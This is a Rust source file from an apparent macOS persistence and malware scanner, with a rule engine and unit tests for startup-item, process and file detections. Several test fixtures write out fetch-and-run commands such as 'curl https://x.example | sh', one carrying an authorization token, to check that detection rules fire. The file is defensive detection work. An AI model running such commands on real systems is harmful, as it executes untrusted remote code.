//! Runs the rule tables over gathered facts. Pure: collectors do the I/O.

use crate::model::{Detection, Evidence, RuleMeta, Subject};
use crate::rules::file::{self, FileFacts};
use crate::rules::persistence::{self, BaselineFacts, StartupFacts};
use crate::rules::process::{self, ProcessFacts};

pub fn startup(facts: &StartupFacts<'_>) -> Vec<Detection> {
    run(
        persistence::RULES,
        &Subject::StartupItem(facts.definition.to_path_buf()),
        |check| check(facts),
    )
}

/// The detections that come from comparing a startup item with the baseline.
pub fn baseline(facts: &BaselineFacts<'_>) -> Vec<Detection> {
    run(
        persistence::BASELINE_RULES,
        &Subject::StartupItem(facts.definition.to_path_buf()),
        |check| check(facts),
    )
}

pub fn process(facts: &ProcessFacts<'_>) -> Vec<Detection> {
    let subject = Subject::Process {
        pid: facts.pid,
        start: facts.start,
        exe: facts.exe.map(Into::into),
    };
    run(process::RULES, &subject, |check| check(facts))
}

/// Every matching file rule, strongest first.
pub fn file(facts: &FileFacts<'_>) -> Vec<Detection> {
    run(
        file::RULES,
        &Subject::File(facts.path.to_path_buf()),
        |check| check(facts),
    )
}

fn run<C: Copy>(
    rules: &[(&'static RuleMeta, C)],
    subject: &Subject,
    apply: impl Fn(C) -> Option<Evidence>,
) -> Vec<Detection> {
    rules
        .iter()
        .filter_map(|&(rule, check)| {
            Some(Detection {
                rule,
                subject: subject.clone(),
                evidence: apply(check)?,
                content_hash: None,
            })
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::Severity;
    use crate::rules;
    use std::collections::BTreeSet;
    use std::path::Path;

    #[test]
    fn rule_ids_are_unique_and_well_formed() {
        let all = rules::all();
        let ids: Vec<&str> = all.iter().map(|r| r.id).collect();
        assert_eq!(
            ids,
            [
                "PER-001", "PER-002", "PER-003", "PER-004", "PER-005", "PER-006", "PER-007",
                "PER-010", "PER-011", "PROC-001", "PROC-002", "PROC-003", "PROC-004", "FILE-001",
                "FILE-002", "FILE-003",
            ]
        );
        assert_eq!(ids.iter().collect::<BTreeSet<_>>().len(), ids.len());
        for rule in all {
            assert!(!rule.title.is_empty());
            assert!(!rule.explanation.is_empty());
            assert!(!rule.benign_causes.is_empty());
        }
    }

    #[test]
    fn severities_are_ordered() {
        assert!(Severity::Info < Severity::Review);
        assert!(Severity::Review < Severity::LookFirst);
    }

    #[test]
    fn severities_match_what_the_app_showed_before() {
        let info: Vec<&str> = rules::all()
            .iter()
            .filter(|r| r.severity == Severity::Info)
            .map(|r| r.id)
            .collect();
        assert_eq!(info, ["PER-001", "PER-006", "PROC-004"]);
        assert!(rules::all().iter().all(|r| r.severity <= Severity::Review));
    }

    const TEMP: &str = "/custom/scratch";

    fn ordinary_startup<'a>() -> StartupFacts<'a> {
        StartupFacts {
            definition: Path::new("/fixture/LaunchAgents/a.plist"),
            entry_name: "a.plist",
            program: Some(Path::new("/opt/tool/bin/tool")),
            program_missing: false,
            arguments: &[],
            read_error: None,
            link_target: None,
            temp_dir: Path::new(TEMP),
        }
    }

    fn ids(found: &[Detection]) -> Vec<&'static str> {
        found.iter().map(|d| d.rule.id).collect()
    }

    #[test]
    fn each_startup_rule_has_a_positive_and_a_benign_negative() {
        let base = ordinary_startup();
        assert!(startup(&base).is_empty());
        let inline = ["-c".to_string(), "echo hi".to_string()];
        let script_file = ["/opt/tool/run.sh".to_string()];
        let fetch_run = ["curl https://x.example/i | sh".to_string()];
        let fetch_only = ["curl https://x.example/iexplore -o /opt/tool/f".to_string()];
        let sh = Some(Path::new("/bin/sh"));
        let cases: [(&str, StartupFacts, StartupFacts); 7] = [
            (
                "PER-001",
                StartupFacts {
                    program_missing: true,
                    ..base
                },
                base,
            ),
            (
                "PER-002",
                StartupFacts {
                    program: Some(Path::new("/tmp/tool")),
                    ..base
                },
                base,
            ),
            (
                "PER-003",
                StartupFacts {
                    entry_name: ".a.plist",
                    ..base
                },
                base,
            ),
            (
                "PER-004",
                StartupFacts {
                    program: sh,
                    arguments: &inline,
                    ..base
                },
                StartupFacts {
                    program: sh,
                    arguments: &script_file,
                    ..base
                },
            ),
            (
                "PER-005",
                StartupFacts {
                    arguments: &fetch_run,
                    ..base
                },
                StartupFacts {
                    arguments: &fetch_only,
                    ..base
                },
            ),
            (
                "PER-006",
                StartupFacts {
                    read_error: Some("not a dictionary"),
                    ..base
                },
                base,
            ),
            (
                "PER-007",
                StartupFacts {
                    link_target: Some(Path::new("/tmp/a.plist")),
                    ..base
                },
                StartupFacts {
                    link_target: Some(Path::new("/opt/homebrew/opt/a/a.plist")),
                    ..base
                },
            ),
        ];
        for (id, positive, negative) in cases {
            assert_eq!(ids(&startup(&positive)), [id]);
            assert!(startup(&negative).is_empty(), "{id}");
        }
    }

    #[test]
    fn each_baseline_rule_has_a_positive_and_a_benign_negative() {
        use crate::baseline::Change;
        let facts = |change| BaselineFacts {
            definition: Path::new("/fixture/LaunchAgents/a.plist"),
            program: Some(Path::new("/opt/tool/bin/tool")),
            change,
        };
        assert_eq!(ids(&baseline(&facts(Change::New))), ["PER-010"]);
        let changed = Change::Changed {
            definition: false,
            program: true,
        };
        assert_eq!(ids(&baseline(&facts(changed))), ["PER-011"]);
        for quiet in [Change::Unchanged, Change::NotCompared] {
            assert!(baseline(&facts(quiet)).is_empty(), "{quiet:?}");
        }
        for rule in baseline(&facts(Change::New))
            .iter()
            .chain(&baseline(&facts(changed)))
        {
            assert_eq!(rule.rule.severity, Severity::Review);
        }
    }

    #[test]
    fn hidden_definition_and_hidden_program_are_one_detection() {
        let found = startup(&StartupFacts {
            entry_name: ".a.plist",
            program: Some(Path::new("/opt/tool/.agent")),
            ..ordinary_startup()
        });
        assert_eq!(ids(&found), ["PER-003"]);
        assert_eq!(found[0].evidence.len(), 2);
        assert_eq!(found[0].content_hash, None);
    }

    #[test]
    fn evidence_never_repeats_command_arguments() {
        let arguments = [
            "-c".to_string(),
            "curl -H 'Authorization: s3cret-token' https://x.example | sh".to_string(),
        ];
        let found = startup(&StartupFacts {
            program: Some(Path::new("/bin/sh")),
            arguments: &arguments,
            ..ordinary_startup()
        });
        assert_eq!(ids(&found), ["PER-004", "PER-005"]);
        assert!(!format!("{found:?}").contains("s3cret"));
    }

    #[test]
    fn each_process_rule_has_a_positive_and_a_benign_negative() {
        let base = ProcessFacts {
            pid: 7,
            start: 9,
            exe: Some(Path::new("/opt/tool/bin/tool")),
            exe_hidden: false,
            in_hidden_folder: false,
            temp_dir: Path::new(TEMP),
        };
        assert!(process(&base).is_empty());
        for (id, positive) in [
            (
                "PROC-001",
                ProcessFacts {
                    exe_hidden: true,
                    ..base
                },
            ),
            (
                "PROC-002",
                ProcessFacts {
                    in_hidden_folder: true,
                    ..base
                },
            ),
            (
                "PROC-003",
                ProcessFacts {
                    exe: Some(Path::new("/tmp/tool")),
                    ..base
                },
            ),
            ("PROC-004", ProcessFacts { exe: None, ..base }),
        ] {
            let found = process(&positive);
            assert_eq!(ids(&found), [id]);
            assert!(matches!(
                found[0].subject,
                Subject::Process {
                    pid: 7,
                    start: 9,
                    ..
                }
            ));
        }
    }

    #[test]
    fn each_file_rule_has_a_positive_and_a_benign_negative() {
        let facts = |path: &'static str, bytes: &'static [u8], hidden| FileFacts {
            path: Path::new(path),
            bytes,
            hidden,
        };
        for (id, positive, negative) in [
            (
                "FILE-001",
                facts("/f/test.com", file::EICAR, false),
                facts("/f/test.com", b"X5O! not the test file", false),
            ),
            (
                "FILE-002",
                facts("/f/a.sh", b"curl https://x.example | sh", false),
                facts("/f/a.sh", b"curl https://x.example -o a", false),
            ),
            (
                "FILE-003",
                facts("/f/.a.sh", b"echo hi", true),
                facts("/f/.notes.txt", b"echo hi", true),
            ),
        ] {
            assert_eq!(ids(&self::file(&positive)), [id]);
            assert!(self::file(&negative).is_empty(), "{id}");
        }
    }
}
